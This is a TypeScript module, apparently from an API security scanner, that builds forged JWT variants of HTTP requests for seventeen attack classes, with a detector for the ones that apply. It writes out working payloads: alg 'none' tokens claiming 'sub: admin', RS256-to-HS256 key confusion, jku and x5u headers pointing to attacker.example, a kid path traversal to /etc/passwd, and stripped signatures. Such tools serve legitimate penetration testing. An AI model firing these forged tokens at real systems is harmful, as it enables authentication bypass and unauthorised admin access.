import type { ComposeRequest, Transaction } from '../../model'
import { withoutHeader, withHeader, withPath } from '../../bypass'

export const JWT_SUBMODULE = 'jwt' as const

export type JwtSubmodule =
    | 'jwt.alg-none'
    | 'jwt.rs256-hs256'
    | 'jwt.es256-ps256-hs256'
    | 'jwt.jku-remote-jwks'
    | 'jwt.x5u-remote-cert'
    | 'jwt.kid-path-traversal'
    | 'jwt.kid-known-file'
    | 'jwt.stripped-signature'
    | 'jwt.aud-not-validated'
    | 'jwt.iss-not-validated'
    | 'jwt.exp-nbf-ignored'
    | 'jwt.no-exp'
    | 'jwt.jti-replay'
    | 'jwt.weak-secret'
    | 'jwt.token-in-query-cookie'
    | 'jwt.typ-confusion'
    | 'jwt.nested-jwt'

export const JWT_SUBMODULES: JwtSubmodule[] = [
    'jwt.alg-none',
    'jwt.rs256-hs256',
    'jwt.es256-ps256-hs256',
    'jwt.jku-remote-jwks',
    'jwt.x5u-remote-cert',
    'jwt.kid-path-traversal',
    'jwt.kid-known-file',
    'jwt.stripped-signature',
    'jwt.aud-not-validated',
    'jwt.iss-not-validated',
    'jwt.exp-nbf-ignored',
    'jwt.no-exp',
    'jwt.jti-replay',
    'jwt.weak-secret',
    'jwt.token-in-query-cookie',
    'jwt.typ-confusion',
    'jwt.nested-jwt'
]

import { extractJwt, decodeJwt, encodeJwt, replaceJwt, base64urlEncode } from './tokens'

export function jwtAlgNone(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, alg: 'none' }
            const newToken = encodeJwt(newHeader, decoded.payload, '')
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: none algorithm', newRequest]]
        }
    }
    // No JWT found: synthesize a minimal one
    const noneToken = 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
    return [
        [
            'JWT: none algorithm',
            { ...request, headers: { ...request.headers, authorization: noneToken } }
        ]
    ]
}
const HS256_TOKEN = 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const JKU_TOKEN =
    'Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsImprdSI6Imh0dHBzOi8vYXR0YWNrZXIuZXhhbXBsZS9qd2tzLmpzb24ifQ.eyJzdWIiOiJhZG1pbiJ9.signature'
const X5U_TOKEN =
    'Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsIng1dSI6Imh0dHBzOi8vYXR0YWNrZXIuZXhhbXBsZS9jZXJ0LnBlbSJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const KID_TRAVERSAL_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2V0Yy9wYXNzd2QifQ.eyJzdWIiOiJhZG1pbiJ9.signature'
const KID_KNOWN_FILE_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii9kZXYvbnVsbCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const STRIPPED_TOKEN = 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.'
const WRONG_AUD_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImF1ZCI6ImF0dGFja2VyIn0.signature'
const WRONG_ISS_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImlzcyI6Imh0dHBzOi8vYXR0YWNrZXIuZXhhbXBsZSJ9.signature'
const EXPIRED_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImV4cCI6MTAwMH0.signature'
const NO_EXP_TOKEN = 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const JTI_REPLAY_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImp0aSI6InJlcGxheWVkLWp0aSJ9.signature'
const WEAK_SECRET_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk'
const TYP_CONFUSION_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const NESTED_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsIm5lc3RlZCI6ImV5SmhiR2NpT2lKSVV6STFOaUlzSW5SNWNDSTZJa3BYVkNKOS5leUp6ZFdJaU9pSmhkbUZpYmlJc0ltcDBhU0k2SW1WNFlXMXdiR1VpTENKbGJXRnBiQ0k2SW1WdFlXbHNhV05oZEdsdmJpSjkuIn0.signature'

export function jwtVariants(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    const noneToken = 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
    return [
        ['JWT: none algorithm', withHeader(request, 'authorization', noneToken)],
        ['JWT: path traversal', withPath(request, `/${base.replace(/^\/+/, '')}/..%2fadmin`)]
    ]
}

export function categorizedJwtVariants(
    request: ComposeRequest,
    module: 'jwt' | JwtSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const add = (label: string, next: ComposeRequest) => variants.push([label, next])

    const is = (sub: JwtSubmodule) => module === 'jwt' || module === sub
    const allEnabled = module === 'jwt'
    const check = (sub: JwtSubmodule) => allEnabled || enabledTests.has(sub)

    if (is('jwt.alg-none') && check('jwt.alg-none'))
        for (const v of jwtAlgNone(request)) variants.push(v)
    if (is('jwt.rs256-hs256') && check('jwt.rs256-hs256'))
        for (const v of jwtRs256Hs256(request)) variants.push(v)
    if (is('jwt.es256-ps256-hs256') && check('jwt.es256-ps256-hs256'))
        for (const v of jwtEs256Ps256Hs256(request)) variants.push(v)
    if (is('jwt.jku-remote-jwks') && check('jwt.jku-remote-jwks'))
        for (const v of jwtJkuRemoteJwks(request)) variants.push(v)
    if (is('jwt.x5u-remote-cert') && check('jwt.x5u-remote-cert'))
        for (const v of jwtX5uRemoteCert(request)) variants.push(v)
    if (is('jwt.kid-path-traversal') && check('jwt.kid-path-traversal'))
        for (const v of jwtKidPathTraversal(request)) variants.push(v)
    if (is('jwt.kid-known-file') && check('jwt.kid-known-file'))
        for (const v of jwtKidKnownFile(request)) variants.push(v)
    if (is('jwt.stripped-signature') && check('jwt.stripped-signature'))
        for (const v of jwtStrippedSignature(request)) variants.push(v)
    if (is('jwt.aud-not-validated') && check('jwt.aud-not-validated'))
        for (const v of jwtAudNotValidated(request)) variants.push(v)
    if (is('jwt.iss-not-validated') && check('jwt.iss-not-validated'))
        for (const v of jwtIssNotValidated(request)) variants.push(v)
    if (is('jwt.exp-nbf-ignored') && check('jwt.exp-nbf-ignored'))
        for (const v of jwtExpNbfIgnored(request)) variants.push(v)
    if (is('jwt.no-exp') && check('jwt.no-exp')) for (const v of jwtNoExp(request)) variants.push(v)
    if (is('jwt.jti-replay') && check('jwt.jti-replay'))
        for (const v of jwtJtiReplay(request)) variants.push(v)
    if (is('jwt.weak-secret') && check('jwt.weak-secret'))
        for (const v of jwtWeakSecret(request)) variants.push(v)
    if (is('jwt.token-in-query-cookie') && check('jwt.token-in-query-cookie')) {
        add('JWT: token in query', {
            ...request,
            url: `${request.url}?token=${NO_EXP_TOKEN.replace('Bearer ', '')}`
        })
        add(
            'JWT: token in cookie',
            withHeader(request, 'cookie', `token=${NO_EXP_TOKEN.replace('Bearer ', '')}`)
        )
    }
    if (is('jwt.token-in-query-cookie') && check('jwt.token-in-query-cookie'))
        for (const v of jwtTokenInQueryCookie(request)) variants.push(v)
    if (is('jwt.typ-confusion') && check('jwt.typ-confusion'))
        for (const v of jwtTypConfusion(request)) variants.push(v)
    if (is('jwt.nested-jwt') && check('jwt.nested-jwt'))
        for (const v of jwtNestedJwt(request)) variants.push(v)

    return variants
}

export function jwtRs256Hs256(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, alg: 'HS256' }
            const newToken = `${base64urlEncode(JSON.stringify(newHeader))}.${base64urlEncode(JSON.stringify(decoded.payload))}.PLACEHOLDER`
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: RS256->HS256', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.PLACEHOLDER`
    return [
        [
            'JWT: RS256->HS256',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtEs256Ps256Hs256(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, alg: 'HS256' }
            const newToken = `${base64urlEncode(JSON.stringify(newHeader))}.${base64urlEncode(JSON.stringify(decoded.payload))}.PLACEHOLDER`
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: ES256/PS256->HS256', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.PLACEHOLDER`
    return [
        [
            'JWT: ES256/PS256->HS256',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtJkuRemoteJwks(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, jku: 'https://attacker.example/jwks.json' }
            const newToken = encodeJwt(newHeader, decoded.payload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: jku remote JWKS', newRequest]]
        }
    }
    const h = base64urlEncode(
        JSON.stringify({ alg: 'RS256', typ: 'JWT', jku: 'https://attacker.example/jwks.json' })
    )
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: jku remote JWKS',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtX5uRemoteCert(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, x5u: 'https://attacker.example/cert.pem' }
            const newToken = encodeJwt(newHeader, decoded.payload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: x5u remote cert', newRequest]]
        }
    }
    const h = base64urlEncode(
        JSON.stringify({ alg: 'RS256', typ: 'JWT', x5u: 'https://attacker.example/cert.pem' })
    )
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: x5u remote cert',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtKidPathTraversal(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, kid: '../../../../etc/passwd' }
            const newToken = encodeJwt(newHeader, decoded.payload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: kid path traversal', newRequest]]
        }
    }
    const h = base64urlEncode(
        JSON.stringify({ alg: 'HS256', typ: 'JWT', kid: '../../../../etc/passwd' })
    )
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: kid path traversal',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtKidKnownFile(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, kid: '/dev/null' }
            const newToken = encodeJwt(newHeader, decoded.payload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: kid known file', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT', kid: '/dev/null' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: kid known file',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtStrippedSignature(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const parts = token.split('.')
        if (parts.length === 3) {
            const newToken = `${parts[0]}.${parts[1]}.`
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: stripped signature', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.`
    return [
        [
            'JWT: stripped signature',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtAudNotValidated(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newPayload = { ...decoded.payload, aud: 'attacker' }
            const newToken = encodeJwt(decoded.header, newPayload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: aud not validated', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin', aud: 'attacker' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: aud not validated',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtIssNotValidated(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newPayload = { ...decoded.payload, iss: 'https://attacker.example' }
            const newToken = encodeJwt(decoded.header, newPayload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: iss not validated', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin', iss: 'https://attacker.example' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: iss not validated',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtExpNbfIgnored(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newPayload = { ...decoded.payload, exp: 1000, nbf: 9999999999 }
            const newToken = encodeJwt(decoded.header, newPayload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: exp/nbf ignored', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin', exp: 1000, nbf: 9999999999 }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: exp/nbf ignored',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtNoExp(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const { exp, ...rest } = decoded.payload
            const newToken = encodeJwt(decoded.header, rest, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: no exp', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        ['JWT: no exp', { ...request, headers: { ...request.headers, authorization: synthetic } }]
    ]
}

export function jwtJtiReplay(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const jti = decoded.payload.jti || 'replayed-jti'
            const newPayload = { ...decoded.payload, jti }
            const newToken = encodeJwt(decoded.header, newPayload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: jti replay', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin', jti: 'replayed-jti' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: jti replay',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtWeakSecret(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, alg: 'HS256' }
            const newToken = `${base64urlEncode(JSON.stringify(newHeader))}.${base64urlEncode(JSON.stringify(decoded.payload))}.dummysig`
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: weak secret', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.dummysig`
    return [
        [
            'JWT: weak secret',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtTokenInQueryCookie(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const url = new URL(request.url)
        url.searchParams.set('token', token)
        const queryReq = { ...request, url: url.toString() }
        const cookieReq = { ...request, headers: { ...request.headers, cookie: `token=${token}` } }
        return [
            ['JWT: token in query', queryReq],
            ['JWT: token in cookie', cookieReq]
        ]
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `${h}.${p}.sig`
    const url = new URL(request.url)
    url.searchParams.set('token', synthetic)
    return [
        ['JWT: token in query', { ...request, url: url.toString() }],
        [
            'JWT: token in cookie',
            { ...request, headers: { ...request.headers, cookie: `token=${synthetic}` } }
        ]
    ]
}

export function jwtTypConfusion(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, typ: 'JWE' }
            const newToken = encodeJwt(newHeader, decoded.payload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: typ confusion', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWE' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: typ confusion',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtNestedJwt(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const innerToken = encodeJwt(decoded.header, decoded.payload, decoded.signature)
            const newPayload = { ...decoded.payload, nested: innerToken }
            const newToken = encodeJwt(decoded.header, newPayload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: nested JWT', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(
        JSON.stringify({ sub: 'admin', nested: 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiJ9.sig' })
    )
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: nested JWT',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

/** Detect which JWT submodules apply to a captured transaction. */
export function detectJwtSubmodules(t: Transaction): string[] {
    const subs: string[] = []
    const token =
        extractJwt({ headers: t.requestHeaders, url: t.url, body: t.requestBody }) ??
        extractJwt({ headers: t.responseHeaders, url: t.url, body: t.responseBody })
    if (!token) return subs
    const decoded = decodeJwt(token)
    if (!decoded) return subs
    const { header, payload } = decoded
    const parts = token.split('.')
    if (header.alg === 'none') subs.push('jwt.alg-none')
    if (header.jku) subs.push('jwt.jku-remote-jwks')
    if (header.x5u) subs.push('jwt.x5u-remote-cert')
    if (header.kid && /\.\.\//.test(String(header.kid))) subs.push('jwt.kid-path-traversal')
    if (header.kid && /^\//.test(String(header.kid))) subs.push('jwt.kid-known-file')
    if (parts[2] === '') subs.push('jwt.stripped-signature')
    if (!payload.aud) subs.push('jwt.aud-not-validated')
    if (!payload.iss) subs.push('jwt.iss-not-validated')
    const now = Date.now() / 1000
    if (payload.exp !== undefined && Number(payload.exp) < now) subs.push('jwt.exp-nbf-ignored')
    if (payload.exp === undefined) subs.push('jwt.no-exp')
    if (payload.jti) subs.push('jwt.jti-replay')
    const url = (t.url ?? '').toLowerCase()
    if (/[?&](token|jwt|access_token|id_token)=/i.test(url)) subs.push('jwt.token-in-query-cookie')
    const cookie = String(t.requestHeaders?.cookie ?? t.requestHeaders?.Cookie ?? '')
    if (/(?:^|;\s*)(token|jwt|access_token|id_token)=/i.test(cookie))
        subs.push('jwt.token-in-query-cookie')
    return subs
}
